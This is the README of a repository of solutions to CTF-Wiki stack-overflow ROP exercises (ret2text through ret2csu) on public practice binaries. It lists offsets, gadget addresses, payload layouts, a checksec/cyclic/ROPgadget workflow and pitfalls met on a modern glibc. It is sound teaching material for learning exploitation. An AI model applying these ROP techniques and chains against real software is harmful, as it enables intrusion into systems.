# CTF-Wiki ROP 实验 · 完整解答（4 基础 + 1 进阶）

> 按教程顺序做完 **ret2text → ret2shellcode → ret2syscall → ret2libc1** 四道 bamboofox 例题，
> 外加中级 ROP 的 **ret2csu**（HITCON level5）。
> 全部在本地 WSL2 里跑通，**每个脚本都实测拿到了 shell**，不是纸上谈兵。
> 纯本地教学用途，不连接任何真实目标。

教程原文：[基本 ROP](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/) ·
[中级 ROP（ret2csu）](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/#ret2csu)
题库原题：[ctf-wiki/ctf-challenges](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow)

---

## 实测环境

| 项目 | 版本 |
|---|---|
| 系统 | Ubuntu 26.04.1 LTS（WSL2） |
| 内核 | 6.18.58.1-microsoft-standard-WSL2 |
| glibc | 2.43（**已移除 `gets`、bss 默认不可执行**） |
| gcc / gdb | 15.2.0 / 17.1（含 pwndbg） |
| pwntools | 4.15.1 |

> ⚠️ 与教程写作年代（glibc 2.23 / 老内核）的差异，直接在题目里踩到了：
> 第 2 题的「跳 bss」写法在本机会 SIGSEGV。详解见 [02 的 README](02-ret2shellcode/README.md)。

---

## 目录结构

```
answer/
├── README.md                       ← 本文件
├── verify_all.py                   ← 一键自检：逐题跑脚本并判定是否拿到 shell
├── 01-ret2text/
│   ├── README.md                   ← 原理/分析/偏移/坑/32-64 差异
│   ├── ret2text.c                  ← 原题源码
│   ├── ret2text                    ← 原版二进制
│   └── exploit_ret2text.py         ← 我的脚本
├── 02-ret2shellcode/
│   ├── README.md
│   ├── ret2shellcode.c             ← 复刻源码（题库未提供）
│   ├── ret2shellcode               ← 原版二进制
│   ├── exploit_ret2shellcode.py         ← 本机可跑（栈上 shellcode）
│   └── exploit_ret2shellcode_classic.py ← 教程原版（跳 bss），本机失败，留作对照
├── 03-ret2syscall/
│   ├── README.md
│   ├── rop.c / rop                 ← 原题源码 + 静态链接二进制
│   ├── exploit_ret2syscall.py
│   └── reference/exploit.py        ← 题库参考答案
├── 04-ret2libc1/
│   ├── README.md
│   ├── ret2libc1.c / ret2libc1
│   ├── exploit_ret2libc1.py
│   └── reference/exploit.py        ← 题库参考答案
└── 05-ret2csu/                     ← 进阶题（64 位，中级 ROP）
    ├── README.md
    ├── level5.c / level5
    ├── exploit_ret2csu.py
    └── reference/exploit.py        ← 题库参考版（依赖 LibcSearcher）
```

---

## 对照表（4 道基础题）

| | 1 ret2text | 2 ret2shellcode | 3 ret2syscall | 4 ret2libc1 |
|---|---|---|---|---|
| 保护 | NX / 无 PIE / 无 canary | 栈可执行(RWE)，bss 是 `rw-p` | NX / 无 PIE / **静态链接** | NX / 无 PIE |
| 位数 | 32 | 32 | 32 | 32 |
| 偏移 | 112 | 112 | 112 | 112 |
| 利用点 | `secure+0x3d` | 栈上的 shellcode | `execve` 系统调用 | `system@plt` |
| 关键地址 | `0x0804863a` | 运行时算（SP+0x16c） | `0x080bb196` / `0x0806eb90` / `0x08049421` / `0x080be408` | `system@plt=0x08048460`、`/bin/sh=0x08048720` |
| payload 长度 | 116 | 116 | 140 | 124 |
| 实测结果 | ✓ shell | ✓ shell | ✓ shell | ✓ shell |

## 进阶题 ret2csu（HITCON level5）

| 项 | 值 |
|---|---|
| 位数 / 保护 | **64 位** / Partial RELRO、无 canary、NX、无 PIE |
| 难点 | 没有 `system`、没有 `/bin/sh`、**没有 `pop rdi` 这类控参 gadget** |
| 破局 | 借 `__libc_csu_init` 里的 `pop rbx..r15; ret`（`0x40061a`）+ `mov rdx,r13; …; call [r12+rbx*8]`（`0x400600`） |
| 偏移 | 136（`0x80` + 8） |
| 三轮 | ① 泄漏 `write` 地址 → 算 libc 基址 ② `read` 把 `execve`+`/bin/sh` 写进 bss ③ `call [bss]` 执行 `execve("/bin/sh", 0, 0)` |
| payload 长度 | 每条链 264 字节 |
| 实测结果 | ✓ shell（连续 3 次 3/3） |

---

## 快速开始

```bash
cd answer

# 一键自检（推荐，逐个跑并判定）
python3 verify_all.py

# 或者单独跑某一题
cd 01-ret2text        && python3 exploit_ret2text.py
cd ../02-ret2shellcode && python3 exploit_ret2shellcode.py
cd ../03-ret2syscall   && python3 exploit_ret2syscall.py
cd ../04-ret2libc1     && python3 exploit_ret2libc1.py
cd ../05-ret2csu       && python3 exploit_ret2csu.py
```

期望的自检输出结尾：

```
  ✓ 01-ret2text/exploit_ret2text.py
  ✓ 02-ret2shellcode/exploit_ret2shellcode.py
  ✓ 03-ret2syscall/exploit_ret2syscall.py
  ✓ 04-ret2libc1/exploit_ret2libc1.py
  ✓ 05-ret2csu/exploit_ret2csu.py

合计: 5/5
```

---

## 通用方法论（五题都是同一套流程）

```bash
# ① 看保护
pwn checksec ./<binary>

# ② 看代码：哪来的输入、有没有现成后门/字符串
objdump -d -M intel --disassemble=main ./<binary>
nm ./<binary> | grep -iE 'system|win|secure|shell'
strings -t x ./<binary> | grep -E '/bin/sh'

# ③ 测偏移（关键：用和 exploit 相同的启动环境，别用 gdb 直接跑）
python3 -c "
from pwn import *
p = process('./<binary>'); p.recv(timeout=1)
p.sendline(cyclic(300)); p.wait()"
gdb -nx -q -batch ./<binary> core -ex 'printf "EIP=%#x\n",$eip'
python3 -c "from pwn import cyclic_find; print(cyclic_find(0x....))"

# ④ 找跳转目标 / gadget
ROPgadget --binary ./<binary> --only 'pop|ret'
ROPgadget --binary ./<binary> --string '/bin/sh'

# ⑤ 拼 payload 跑
python3 exploit_xxx.py
```

四道基础题的偏移恰好都是 **112 = 0x6c + 4**，因为它们用的是同一个 `char buf[100]` 模板；
进阶题 ret2csu 是 `char buf[128]`，偏移 **136 = 0x80 + 8**（64 位，saved rbp 占 8 字节）。

---

## 踩过的坑（都是实测出来的）

1. **Ubuntu 的 i386 gcc 默认 16 字节栈对齐**，自己重编译靶机时 `main` 会变成
   `leave; lea esp,[ecx-4]; ret`，覆盖返回地址直接失效 —— 编译要加 `-mpreferred-stack-boundary=2`。
2. **glibc 2.43 删掉了 `gets`**，`nm -D libc.so.6 | grep gets` 查不到，gcc 15 直接报错。
   题库给的是 2016 年的老二进制，跑得动；自己写靶机源码要换成等价实现。
3. **`RWX: Has RWX segments` 说的是栈**（`GNU_STACK RWE`），不代表 bss 可执行，
   要用 `gdb` 的 `info proc mappings` 看真实权限。
4. **core 文件必须落在 Linux 原生文件系统**，写进 `/mnt/e` 会得到坏 core。
5. **pwndbg 里没有 `pattern create/offset`**，等价命令是 `cyclic` / `cyclic -l`。
6. **自动化发命令要等一下**：靶机 stdin 行缓冲，`gets` 会把已到达的数据一次读进 stdio 缓冲，
   发早了会被吞掉，`/bin/sh` 直接 EOF 退出（第 4 题表现为"偶尔失败"）。
7. **参考答案都是 Python 2 风格**，`'A'*112 + p32(...)` 在 py3 下 `str+bytes` 直接 TypeError。
8. **ret2csu 的 libc 必须用本机那份**：题库附带的 `libc.so.6` 是 2016 年的 2.23，
   而进程实际跑的是本机 glibc 2.43，用附带那份算基址会错；`ELF.libc` 会自动找对。

---

## 32 位 vs 64 位（跨五题汇总）

| 关注点 | 32 位（第 1–4 题） | 64 位（第 5 题 ret2csu） |
|---|---|---|
| 返回地址大小 | 4 字节，`p32()` | 8 字节，`p64()` |
| 参数传递 | 全部压栈（cdecl） | rdi / rsi / rdx / rcx / r8 / r9 |
| ret2text | 直接改返回地址 | 同样，但注意栈对齐 |
| ret2shellcode | 老二进制栈可执行 | 现代必 NX，得 `mprotect` 改页权限 |
| ret2syscall | `int 0x80`，eax/ebx/ecx/edx，execve=0xb | `syscall`，rax/rdi/rsi/rdx，execve=0x3b |
| ret2libc | `[ret][假ret][arg]` | `pop rdi; ret` + 16 字节对齐 |
| 控参 gadget | `pop eax/ebx/ecx; ret` 很常见 | 小程序的 `pop rdi` 常常没有 → **ret2csu** |
| 地址里的 `\x00` | 32 位地址一般没有 | `p64` 高位全是 `\x00` → `gets` 截断，改用 `read` |

> 第 5 题之所以必须用 `read` 而不是 `gets`，就是为了避开 `\x00` 截断。题目这么设计是有原因的。

---

## 免责声明

所有二进制均为公开 CTF 教学题目（ctf-challenges 仓库），全部在本地 `process()` 中运行，
不涉及任何真实主机或网络目标。内容仅用于理解栈溢出与 ROP 的防御性知识。
